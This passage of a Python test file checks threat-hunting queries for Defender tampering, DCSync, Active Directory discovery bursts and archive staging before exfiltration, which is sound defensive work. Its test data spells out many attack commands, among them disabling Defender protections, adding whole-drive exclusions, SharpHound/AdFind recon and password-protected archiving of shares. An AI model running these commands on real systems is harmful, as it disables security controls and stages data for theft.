    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring 0", None),
    (PS, "powershell Set-MpPreference -MAPSReporting 2 -SubmitSamplesConsent 1", None),
    (PS, "powershell Update-MpSignature", None),
    (PS, "powershell Set-MpPreference -ScanScheduleDay 0", None),
    (PS, "powershell Add-MpPreference -AttackSurfaceReductionRules_Ids 56a863a9-875e-4185-98a7-b882c64b5ce5 -AttackSurfaceReductionRules_Actions Enabled", None),
    (PS, r"powershell Add-MpPreference -AttackSurfaceReductionOnlyExclusions C:\Tools\app.exe", None),
    (PS, r"powershell Remove-MpPreference -ExclusionPath C:\Temp", None),
    (MPCMD, '"C:\\Program Files\\Windows Defender\\MpCmdRun.exe" -SignatureUpdate', None),
    (MPCMD, "MpCmdRun.exe -RemoveDefinitions -DynamicSignatures", None),
    (SYS32 + "sc.exe", "sc query WinDefend", None),
    (SYS32 + "sc.exe", "sc config WinDefend start= auto", None),
    (SYS32 + "reg.exe", 'reg query "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender"', None),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 0 /f', None),
    # tester findings: CIM -Name alias and piped CimClass
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -Name Set -Arguments @{DisableRealtimeMonitoring=$true}", "MSFT_MpPreference"),
    (PS, "powershell Get-CimClass -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference | Invoke-CimMethod -MethodName Set -Arguments @{DisableRealtimeMonitoring=$true}", "MSFT_MpPreference"),
    # threat default action aliases, Unknown level, per-threat-ID Allow
    (PS, "powershell Set-MpPreference -htdefac Allow -stdefac Allow", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -UnknownThreatDefaultAction Allow", "Protection Disabled"),
    (PS, "powershell Add-MpPreference -ThreatIDDefaultAction_Ids 2147735505 -ThreatIDDefaultAction_Actions Allow", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -HighThreatDefaultAction Quarantine", None),
    # policy forms of routinely-taking-action, script scanning and block-at-first-sight
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableRoutinelyTakingAction /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection" /v DisableScriptScanning /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Spynet" /v DisableBlockAtFirstSeen /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableRoutinelyTakingAction /t REG_DWORD /d 0 /f', None),
    # intrusion prevention and archive scanning
    (r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh -c Set-MpPreference -dips 1", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableIntrusionPreventionSystem $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableArchiveScanning $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -dips $false", None),
    # Set-Service -Status Stopped
    (PS, "powershell Set-Service -Name WinDefend -Status Stopped", "WinDefend Service"),
    (PS, "powershell Set-Service -Name WinDefend -Status Running", None),
    # statement bounds: sc config across ';' and policy re-enable followed by a check
    (PS, 'powershell.exe -c "sc.exe config WinDefend start= auto; sc.exe config DiagTrack start= disabled"', None),
    (PS, "powershell.exe -ExecutionPolicy Bypass -Command \"Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 0 -Type DWord; if ((Get-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender').DisableAntiSpyware -eq 1) { exit 1 } else { exit 0 }\"", None),
    (PS, "powershell New-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 1 -PropertyType DWord -Force", "Policy Registry"),
    # whole-drive exclusions: wildcard, end of statement, closing quotes and brackets
    (PS, r"powershell Add-MpPreference -ExclusionPath C:\*", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath C:\; Start-Sleep 1", "Broad or User-Writable Exclusion"),
    (PS, "powershell -c \"Add-MpPreference -ExclusionPath 'C:\\'\"", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath @('C:\')", "Broad or User-Writable Exclusion"),
    (PS, r'powershell -c "& {Add-MpPreference -ExclusionPath C:\}"', "Broad or User-Writable Exclusion"),
    (PS, r'powershell -c "Add-MpPreference -ExclusionPath \"C:\\\""', "Broad or User-Writable Exclusion"),
    (PS, r'powershell -c "Add-MpPreference -ExclusionPath \"C:\*\""', "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath C:\*.*", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath C:/", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath $env:SystemDrive\ -Force", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath $env:SystemDrive\Builds", "Defender Exclusion Added"),
    # forward slashes, and the ${env:NAME} form
    *[(PS, "powershell Add-MpPreference -ExclusionPath " + p, "Broad or User-Writable Exclusion") for p in (
        "C:/Users/Public", "'C:/ProgramData/x'", r"C:\Users/bob", "${env:TEMP}", r'"${env:ProgramData}\x"', "${env:SystemDrive}", r"${env:SystemDrive}\ -Force", "${env:SystemDrive}/")],
    (PS, 'powershell -c "& {Add-MpPreference -ExclusionPath $env:SystemDrive}"', "Broad or User-Writable Exclusion"),
    *[(PS, "powershell Add-MpPreference -ExclusionPath " + p, "Defender Exclusion Added") for p in (
        "D:/Builds/agent", r"${env:SystemDrive}\Builds", "${env:SystemDrive}/Builds", r"${env:ProgramFiles}\App", "D:/UserData/x")],
    (PS, r"powershell try { Add-MpPreference -ExclusionPath D:\Builds } catch { 'Error:' }", "Defender Exclusion Added"),
    (PS, r"powershell Add-MpPreference -ExclusionPath D:\Builds\*", "Defender Exclusion Added"),
    (PS, r"powershell Add-MpPreference -ExclusionPath D:\Builds\; Set-Location C:\*", "Defender Exclusion Added"),
    (PS, r"powershell Add-MpPreference -ExclusionPath C:\*.log", "Defender Exclusion Added"),
]


def test_defender_tampering_cql():
    for image, cmd, want in DEFENDER_CASES:
        got = cql_label("cql/defense-evasion/defender-tampering.cql", "explorer.exe", image, cmd)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)
    # sort() keeps 200 rows by default, which would cut the rare rows
    assert "| sort(ExecCount, order=desc, limit=20000)" in _read("cql/defense-evasion/defender-tampering.cql")



# ---------- T1003.006 DCSync from a non-DC account (SPL) ----------
def dcsync_spl(acct, props, properties=None):
    """props is the event _raw; properties emulates the extracted Properties field (classic: first line only)."""
    spl = _read("spl/credential-access/dcsync-replication-from-non-dc.spl")
    assert spl, "DCSync SPL hunt missing"
    excluded = [x for grp in re.findall(r"NOT in\(acct, ([^)]*)\)", spl) for x in re.findall(r'"([^"]+)"', grp)]
    sync = [x for grp in re.findall(r"NOT like\(acct, ([^)]*)\)", spl) for x in re.findall(r'"([^"]+)"', grp)]
    acct = acct.lower()
    if acct in excluded or any(acct.startswith(x.rstrip("%")) for x in sync):
        return None
    base = spl.split("EventCode=4662", 1)[1].split("```", 1)[0]
    if not any(t.lower() in props.lower() for t in re.findall(r'"([^"]+)"', base)):
        return None  # indexed prefilter
    if properties and "coalesce(mvjoin(Properties" in spl:
        props = properties
    labels = re.findall(r'match\(props, "((?:[^"\\]|\\.)*)"\), "([^"]+)"', spl)
    assert labels, "no case() labels parsed"
    return next((label for rx_, label in labels if re.search(py(rx_), props.lower())), None)


ALL, GET, FILT = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2", "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2", "89e95b76-444d-4c62-991a-0facbeda640c"


def test_dcsync_spl():
    cases = [
        ("jdoe", "%%7688 {" + ALL.upper() + "} {19195a5b-6da0-11d0-afd3-00c04fd930c9}", "Get-Changes-All"),
        ("jdoe", "%%7688 " + GET + " " + ALL, "Get-Changes-All"),  # no braces, both rights
        ("WS01$", "%%7688 {" + GET + "}", "DS-Replication-Get-Changes"),  # non-DC machine account
        ("svc_backup", "%%7688 {" + FILT + "}", "Filtered-Set"),
        ("DC01$", "%%7688 {" + ALL + "}", None),
        ("MSOL_1a2b3c4d5e6f", "%%7688 {" + ALL + "}", None),
        ("jdoe", "%%7685 {bf967a86-0de6-11d0-a285-00aa003049e2}", None),
        ("jdoe", "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd3}", None),  # off-by-one GUID
        ("MSOL_1a2b3c4d5e6f_bkp", "%%7688 {" + ALL + "}", "Get-Changes-All"),  # prefix look-alike of the allowlisted connector
        ("msolX1a2b3c4d5e6f", "%%7688 {" + ALL + "}", "Get-Changes-All"),
        ("eviladmin", "\tProperties:\t\tControl Access\n\t{" + ALL + "}\n\t{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "Get-Changes-All", "Control Access"),
        ("eviladmin", "Properties: Control Access  Replicating Directory Changes All  domainDNS", "Get-Changes-All"),  # evt_resolve_ad_obj=1
        ("eviladmin", "Properties: Control Access  Replicating Directory Changes In Filtered Set  domainDNS", "Filtered-Set"),
        ("eviladmin", "Properties: Control Access  Replicating Directory Changes  domainDNS", "DS-Replication-Get-Changes"),
    ]
    for acct, props, want, *properties in cases:
        got = dcsync_spl(acct, props, *properties)
        assert (got is None) if want is None else (got and want in got), (acct, props, got, want)


# ---------- T1482 / T1087.002 / T1069.002 AD discovery burst (SPL) ----------
def discovery_cats(image, cmd, parent="explorer.exe", parent_cmd=""):
    spl = _read("spl/discovery/ad-discovery-burst.spl")
    assert spl, "AD discovery SPL hunt missing"
    excl = spl_matches(spl)[0].replace("\\\\", "\\")  # SPL string unescape, as below
    pcl = re.search(r'match\(lower\(coalesce\(ParentCommandLine, ""\)\), "((?:[^"\\]|\\.)*)"\)', spl)
    assert pcl, "ParentCommandLine exclusion missing"
    excl_cmd = pcl.group(1).replace("\\\\", "\\")  # SPL string unescape: "\\\\" is regex \\ (one literal backslash)
    if re.search(excl, parent.lower()) or re.search(excl_cmd, parent_cmd.lower()):
        return set()
    cl = (image + " " + cmd).lower()
    cats = re.findall(r'eval c_\w+=if\(match\(cl, "((?:[^"\\]|\\.)*)"\), "([^"]+)"', spl)
    assert len(cats) >= 5, "category evals not parsed"
    return {label for rx_, label in cats if re.search(py(rx_), cl)}


def discovery_burst(events):
    spl = _read("spl/discovery/ad-discovery-burst.spl")
    assert spl, "AD discovery SPL hunt missing"
    need = int(re.search(r"eval min_categories=(\d+)", spl).group(1))
    groups = defaultdict(set)
    for t, host, user, image, cmd, parent, *pcmd in events:
        groups[(t // 600, host, user)] |= discovery_cats(image, cmd, parent, *pcmd)
    return {k[1:]: v for k, v in groups.items() if len(v) >= need or "AD Recon Tool" in v}


S32 = "c:\\windows\\system32\\"


def test_ad_discovery_categories():
    cases = [
        (S32 + "nltest.exe", "nltest /domain_trusts /all_trusts", "Domain Trust"),
        (S32 + "nltest.exe", "nltest.exe /dclist:corp.local", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADTrust -Filter *", "Domain Trust"),
        (S32 + "dsquery.exe", 'dsquery * -filter "(objectClass=trustedDomain)" -attr *', "Domain Trust"),
        (S32 + "net.exe", 'net group "domain admins" /domain', "Privileged Group"),
        (S32 + "net1.exe", 'C:\\Windows\\system32\\net1  group "Enterprise Admins" /domain', "Privileged Group"),
        (S32 + "net.exe", "net localgroup administrators", "Privileged Group"),
        (S32 + "net.exe", "net user /domain", "Domain Accounts"),
        (S32 + "dsquery.exe", "dsquery computer -limit 0", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADComputer -Filter *", "Domain Accounts"),
        ("c:\\users\\public\\af.exe", 'AdFind.exe -f "(objectcategory=person)"', "AD Recon Tool"),
        ("c:\\temp\\sh.exe", "SharpHound.exe --CollectionMethods All", "AD Recon Tool"),
        (S32 + "whoami.exe", "whoami /all", "Host & Network"),
        (S32 + "ipconfig.exe", "ipconfig /all", "Host & Network"),
        (S32 + "systeminfo.exe", "systeminfo", "Host & Network"),
        (S32 + "arp.exe", "arp -a", "Host & Network"),
        (S32 + "route.exe", "route print", "Host & Network"),
        (S32 + "net.exe", "net view /all", "Host & Network"),
        (S32 + "quser.exe", "quser", "Host & Network"),
        (S32 + "net.exe", "net user /dom", "Domain Accounts"),
        (S32 + "net.exe", "net user /DOMA", "Domain Accounts"),
        (S32 + "net.exe", 'net group "Domain Computers" /domain', "Privileged Group"),
        (S32 + "net.exe", 'net group "Domain Controllers" /domain', "Privileged Group"),
        (S32 + "net.exe", 'net group /dom "Domain Admins"', "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell -c net group 'Domain Admins' /domain", "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-DomainTrust", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", 'powershell Get-DomainGroupMember -Identity "Domain Admins"', "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-DomainUser -Properties samaccountname", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-NetComputer", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", 'powershell Get-NetGroupMember "Domain Admins"', "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()", "Domain Trust"),
        (S32 + "dsquery.exe", 'dsquery * -filter "(objectCategory=trustedDomain)" -attr *', "Domain Trust"),
        ("c:\\users\\public\\svc.exe", "C:\\Users\\Public\\svc.exe -gcb -sc trustdmp", "AD Recon Tool"),
        ("c:\\users\\public\\svc.exe", "C:\\Users\\Public\\svc.exe -c All --zipfilename x.zip", "AD Recon Tool"),
        (S32 + "wbem\\wmic.exe", "wmic useraccount get name,sid", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", 'powershell ([adsisearcher]"(objectCategory=user)").FindAll()', "Domain Accounts"),
        (S32 + "ipconfig.exe", "ipconfig -all", "Host & Network"),
        (S32 + "net.exe", "net users /domain", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell -c \"Get-CimInstance -ClassName Win32_UserAccount -Filter 'Domain=CORP'\"", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell gwmi win32_useraccount", "Domain Accounts"),
        (S32 + "whoami.exe", "whoami -all", "Host & Network"),
        (S32 + "whoami.exe", "whoami -groups", "Host & Network"),
        ("c:\\users\\public\\svc.exe", "svc.exe -f \"(objectcategory=person)\" > ad_users.txt", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c Group,LocalAdmin,Session,Trusts", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c \"All\"", "AD Recon Tool"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell (New-Object DirectoryServices.DirectorySearcher(\"(objectCategory=user)\")).FindAll()", "Domain Accounts"),
        # benign look-alikes
        (S32 + "net.exe", "net user newhire P@ssw0rd! /add /domain", None),
        (S32 + "net.exe", 'net group "Domain Admins" bob /add /domain', None),
        (S32 + "net.exe", "net use Z: \\\\fs01\\users /persistent:yes", None),
        ("c:\\program files\\dotnet\\dotnet.exe", "dotnet user-secrets list", None),
        (S32 + "netsh.exe", "netsh interface ip show config", None),
        (S32 + "whoami.exe", "whoami", None),
        (S32 + "net.exe", "net localgroup administrators bob /add", None),
        (S32 + "net.exe", "net user bob", None),
        (S32 + "ipconfig.exe", "ipconfig /flushdns", None),
        # tester findings
        (S32 + "dsquery.exe", 'dsquery group -name "Domain Admins"', "Privileged Group"),
        (S32 + "dsget.exe", 'dsget group "CN=Domain Admins,CN=Users,DC=corp,DC=local" -members', "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADGroup 'Domain Admins' -Properties member", "Privileged Group"),
        (S32 + "wbem\\wmic.exe", "wmic /namespace:\\\\root\\MicrosoftActiveDirectory path Microsoft_DomainTrustStatus get TrustedDomain", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-CimInstance -Namespace root/MicrosoftActiveDirectory -ClassName Microsoft_DomainTrustStatus", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADObject -Filter 'ObjectClass -eq \"trustedDomain\"'", "Domain Trust"),
        (S32 + "wbem\\wmic.exe", "wmic /namespace:\\\\root\\directory\\ldap path ds_user get ds_samaccountname", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-WmiObject -Namespace root\\directory\\ldap -Class ds_group", "Domain Accounts"),
        ("c:\\users\\public\\svc.exe", 'C:\\Users\\Public\\svc.exe -f "(&(objectcategory=person)(samaccountname=*))"', "AD Recon Tool"),
        ("c:\\users\\public\\svc.exe", "svc.exe -sc adinfo", "AD Recon Tool"),
        ("c:\\users\\public\\upd.exe", "C:\\Users\\Public\\upd.exe -c Default --OutputDirectory C:\\Users\\Public", "AD Recon Tool"),
        ("c:\\users\\public\\upd.exe", "upd.exe -c Group,ACL,ObjectProps", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c all -d corp.local", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", 's.exe -c "Session,LocalAdmin" --zipfilename a.zip', "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c dconly,trusts", "AD Recon Tool"),
        (S32 + "whoami.exe", "whoami /user /groups", "Host & Network"),
        (S32 + "whoami.exe", "whoami.exe /PRIV /ALL", "Host & Network"),
        (S32 + "shutdown.exe", 'shutdown.exe -r -t 3600 -c "All open applications will be closed for patching"', None),
        (S32 + "shutdown.exe", 'shutdown -r -f -t 300 -c "Session will end: maintenance window"', None),
        (S32 + "curl.exe", "curl.exe -s -c session.txt -b session.txt https://intranet.corp.local/api/login", None),
    ]
    for image, cmd, want in cases:
        got = discovery_cats(image, cmd)
        assert (not got) if want is None else want in got, (cmd, got, want)
    chained = discovery_cats(S32 + "cmd.exe", 'cmd /c whoami /groups & nltest /domain_trusts & net group "domain admins" /domain')
    assert len(chained) == 3, chained
    # "dsquery user" is one category, not also Host & Network via "query user"
    assert discovery_cats(S32 + "dsquery.exe", "dsquery user -name jdoe") == {"Domain Accounts"}
    assert discovery_cats(S32 + "query.exe", "query user") == {"Host & Network"}
    assert not discovery_cats(S32 + "whoami.exe", "whoami /all", "C:\\Windows\\CCM\\CcmExec.exe")
    assert not discovery_cats(S32 + "ipconfig.exe", "ipconfig /all", "C:\\Program Files (x86)\\Microsoft Intune Management Extension\\AgentExecutor.exe")
    assert not discovery_cats(S32 + "whoami.exe", "whoami /all", "C:\\Program Files (x86)\\Microsoft Intune Management Extension\\Microsoft.Management.Services.IntuneWindowsAgent.exe")
    # agent image names outside their install folders are not excluded
    assert "Privileged Group" in discovery_cats(S32 + "net.exe", 'net group "domain admins" /domain', "C:\\Users\\Public\\ccmexec.exe")
    assert discovery_cats(S32 + "ipconfig.exe", "ipconfig /all", "C:\\Users\\Public\\agentexecutor.exe")
    # agent folder names outside the real install roots are not excluded
    for pcmd in ["cmd.exe /c C:\\ProgramData\\ccm\\recon.bat",
                 "powershell.exe -File C:\\Users\\bob\\AppData\\Local\\Temp\\IMECache\\x.ps1",
                 'cmd /c "C:\\Windows\\Temp\\ccmcache\\r.cmd"']:
        assert "Privileged Group" in discovery_cats(S32 + "net.exe", 'net group "domain admins" /domain', S32 + "cmd.exe", pcmd), pcmd


def test_ad_discovery_burst():
    n = S32 + "net.exe"
    attack = [
        (10, "ws01", "jdoe", S32 + "whoami.exe", "whoami /all", "cmd.exe"),
        (60, "ws01", "jdoe", S32 + "nltest.exe", "nltest /domain_trusts", "cmd.exe"),
        (120, "ws01", "jdoe", n, 'net group "domain admins" /domain', "cmd.exe"),
        (121, "ws01", "jdoe", S32 + "net1.exe", 'net1 group "domain admins" /domain', n),
    ]
    assert ("ws01", "jdoe") in discovery_burst(attack)
    assert ("srv9", "svc") in discovery_burst([(5, "srv9", "svc", "c:\\temp\\adfind.exe", "adfind -sc trustdmp", "cmd.exe")])
    benign = [
        (10, "ws02", "it", S32 + "ipconfig.exe", "ipconfig /all", "cmd.exe"),
        (20, "ws02", "it", S32 + "whoami.exe", "whoami /all", "cmd.exe"),
        (30, "ws03", "admin", n, 'net group "domain admins" /domain', "cmd.exe"),
        (40, "ws04", "bob", n, "net use H: \\\\fs01\\home\\bob", "gpscript.exe"),
        (50, "ws05", "SYSTEM", S32 + "systeminfo.exe", "systeminfo", "C:\\Windows\\CCM\\CcmExec.exe"),
        (51, "ws05", "SYSTEM", S32 + "nltest.exe", "nltest /dclist:corp", "C:\\Windows\\CCM\\CcmExec.exe"),
        (52, "ws05", "SYSTEM", n, "net user /domain", "C:\\Windows\\CCM\\CcmExec.exe"),
        (10, "ws06", "amy", S32 + "whoami.exe", "whoami /all", "cmd.exe"),  # 3 categories but spread over 3 windows
        (700, "ws06", "amy", S32 + "nltest.exe", "nltest /domain_trusts", "cmd.exe"),
        (1400, "ws06", "amy", n, "net user /domain", "cmd.exe"),
        # SCCM / Intune scripts: discovery binaries are children of a powershell wrapper the agent started
        (60, "ws07", "SYSTEM", n, "net.exe localgroup administrators", S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Windows\\CCM\\ScriptStore\\LocalAdminAudit.ps1"),
        (61, "ws07", "SYSTEM", S32 + "nltest.exe", "nltest.exe /dclist:corp.local", S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Windows\\CCM\\ScriptStore\\LocalAdminAudit.ps1"),
        (62, "ws07", "SYSTEM", S32 + "systeminfo.exe", "systeminfo.exe", S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Windows\\CCM\\ScriptStore\\LocalAdminAudit.ps1"),
        (60, "ws08", "SYSTEM", S32 + "whoami.exe", "whoami /groups", S32 + "windowspowershell\\v1.0\\powershell.exe", '"powershell.exe" -NoProfile -executionPolicy bypass -file "C:\\Windows\\IMECache\\HealthScripts\\abc_1\\detect.ps1"'),
        (61, "ws08", "SYSTEM", n, "net localgroup administrators", S32 + "windowspowershell\\v1.0\\powershell.exe", '"powershell.exe" -NoProfile -executionPolicy bypass -file "C:\\Windows\\IMECache\\HealthScripts\\abc_1\\detect.ps1"'),
        (62, "ws08", "SYSTEM", n, "net user jdoe /domain", S32 + "windowspowershell\\v1.0\\powershell.exe", '"powershell.exe" -NoProfile -executionPolicy bypass -file "C:\\Windows\\IMECache\\HealthScripts\\abc_1\\detect.ps1"'),
        # SCCM package program run from ccmcache by a cmd wrapper
        (60, "ws09", "SYSTEM", n, "net localgroup administrators", S32 + "cmd.exe", 'C:\\WINDOWS\\system32\\cmd.exe /c "C:\\WINDOWS\\ccmcache\\4\\inventory.cmd"'),
        (61, "ws09", "SYSTEM", S32 + "wbem\\wmic.exe", "wmic useraccount get name,sid,disabled", S32 + "cmd.exe", 'C:\\WINDOWS\\system32\\cmd.exe /c "C:\\WINDOWS\\ccmcache\\4\\inventory.cmd"'),
        (62, "ws09", "SYSTEM", S32 + "ipconfig.exe", "ipconfig /all", S32 + "cmd.exe", 'C:\\WINDOWS\\system32\\cmd.exe /c "C:\\WINDOWS\\ccmcache\\4\\inventory.cmd"'),
    ]
    assert discovery_burst(benign) == {}, discovery_burst(benign)

# ---------- T1560.001 / T1074.001 archive staging before exfil (KQL) ----------
PW, SPLIT, MASS, STAGE, REN = "Password-Protected", "Split Archive Volumes", "Network Share or Mass User Data", "Staging Path", "Renamed Archiver"
ARCHIVE_CASES = [  # (FileName, ProcessCommandLine, InitiatingProcessFileName, ProcessVersionInfoOriginalFileName, label, severity)
    ("7z.exe", r'"C:\Program Files\7-Zip\7z.exe" a -pInfected123 -mhe=on C:\ProgramData\out.7z \\fs01\finance$\*', "cmd.exe", "7z.exe", PW, "critical"),
    ("7za.exe", r"7za.exe a -mx9 -v500m -r C:\Windows\Temp\d.7z C:\Users\bob\Documents\*", "cmd.exe", "7za.exe", SPLIT, "high"),
    ("rar.exe", r"rar.exe a -hpS3cret -r -v200m c:\perflogs\1\x.rar \\dc01\SYSVOL", "powershell.exe", "Rar.exe", PW, "critical"),
    ("WinRAR.exe", r'"C:\Program Files\WinRAR\WinRAR.exe" a -r C:\Users\Public\Music\x.rar "C:\Users\amy\Documents\"', "cmd.exe", "WinRAR.exe", MASS, "high"),
    ("7zr.exe", r"7zr.exe a -t7z C:\Users\amy\AppData\Local\Temp\a.7z C:\temp\notes.txt", "cmd.exe", "7zr.exe", STAGE, "high"),
    ("winupd.exe", r"C:\Tools\winupd.exe a -t7z D:\exp\q.7z D:\projects\src", "cmd.exe", "7z.exe", REN, "high"),
    ("r.exe", r"r.exe a -pX123 -m5 x.rar *.docx", "cmd.exe", "Rar.exe", PW, "critical"),
    ("tar.exe", r"tar.exe -czf C:\Users\Public\l.tgz C:\Users\bob\Desktop", "cmd.exe", "bsdtar", MASS, "high"),
    ("tar.exe", r"tar -a -c -f C:\ProgramData\x.zip D:\src", "cmd.exe", "bsdtar", STAGE, "high"),
    ("TAR.EXE", r"TAR.EXE cf C:\Windows\Temp\o.tar D:\data", "cmd.exe", "bsdtar", STAGE, "high"),
    ("makecab.exe", r"makecab.exe C:\Users\amy\Documents\salaries.xlsx C:\ProgramData\s.cab", "cmd.exe", "makecab.exe", STAGE, "high"),
    ("diantz.exe", r"diantz.exe \\fs01\hr\employees.xlsx C:\temp\e.cab", "cmd.exe", "diantz.exe", MASS, "high"),
    ("powershell.exe", r'powershell -c "Compress-Archive -Path C:\Users\bob\Documents\* -DestinationPath $env:TEMP\d.zip"', "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("pwsh.exe", r"pwsh -c \"[IO.Compression.ZipFile]::CreateFromDirectory('\\fs\share','C:\ProgramData\s.zip')\"", "cmd.exe", "pwsh.dll", MASS, "high"),
    ("powershell.exe", r'powershell.exe -nop -c "compress-archive -path D:\hr -destinationpath C:\Users\Public\h.zip"', "wmiprvse.exe", "PowerShell.EXE", STAGE, "high"),
    ("7z.exe", r"7z a -p -r C:\Users\Public\x.7z C:\*", "cmd.exe", "7z.exe", PW, "critical"),
    ("rar.exe", r"RAR.EXE A -HPpass -V100M out.rar \\nas\backup\*", "cmd.exe", "Rar.exe", PW, "critical"),
    ("7z.exe", r'7z a "-v2g" e:\x.7z D:\db', "cmd.exe", "7z.exe", SPLIT, "high"),
    ("7z.exe", r"7z a -r out.7z C:\*", "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe u C:\$Recycle.Bin\s.7z D:\f\*.pdf", "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a -pP@ss C:\Users\amy\AppData\Local\Temp\a.7z D:\notes", "cmd.exe", "7z.exe", PW, "critical"),  # password + staging
    ("7z.exe", r"7z.exe a -pP@ss D:\out\a.7z D:\notes", "cmd.exe", "7z.exe", PW, "high"),  # password alone
    ("7z.exe", r"C:\Program Files\7-Zip\7z.exe a -mhe -pX D:\o.7z \\srv\it\*", "java.exe", "7z.exe", PW, "critical"),  # unquoted path; java but no build folder
    ("7z.exe", r"7z a -pX C:\ProgramData\out\l.7z \\fs\hr\*", "java.exe", "7z.exe", PW, "critical"),  # build parent + \out\ folder, but a password: never excluded
    # benign look-alikes
    ("7zFM.exe", r'"C:\Program Files\7-Zip\7zFM.exe" "C:\Users\amy\Downloads\a.7z"', "explorer.exe", "7zFM.exe", None, None),
    ("7zG.exe", r'"C:\Program Files\7-Zip\7zG.exe" a -i#7zMap1:28:7zEvent2 -ad -saa -- "C:\Users\amy\Documents\"', "explorer.exe", "7zG.exe", None, None),
    ("7z.exe", r"7z.exe x C:\Users\amy\Downloads\tools.zip -oC:\Users\amy\Downloads\tools -pinfected", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z e -y C:\ProgramData\pkg.7z -oC:\ProgramData\pkg", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z l -slt C:\Users\Public\x.7z", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z t -pX \\fs\a.7z", "cmd.exe", "7z.exe", None, None),
    ("WinRAR.exe", r'"C:\Program Files\WinRAR\WinRAR.exe" "C:\Users\amy\Downloads\invoice.rar"', "explorer.exe", "WinRAR.exe", None, None),
    ("WinRAR.exe", r"WinRAR.exe x -ibck C:\Users\amy\Downloads\a.rar *.* C:\Users\amy\Downloads\a\\", "explorer.exe", "WinRAR.exe", None, None),
    ("7z.exe", r"7z.exe a -tzip D:\agent\_work\1\s\build\docs.zip D:\agent\_work\1\s\docs\*.pdf", "MSBuild.exe", "7z.exe", None, None),
    ("tar.exe", r"tar.exe -czf C:\Users\dev\AppData\Local\Temp\x\target\app.tgz -C C:\x target", "java.exe", "bsdtar", None, None),
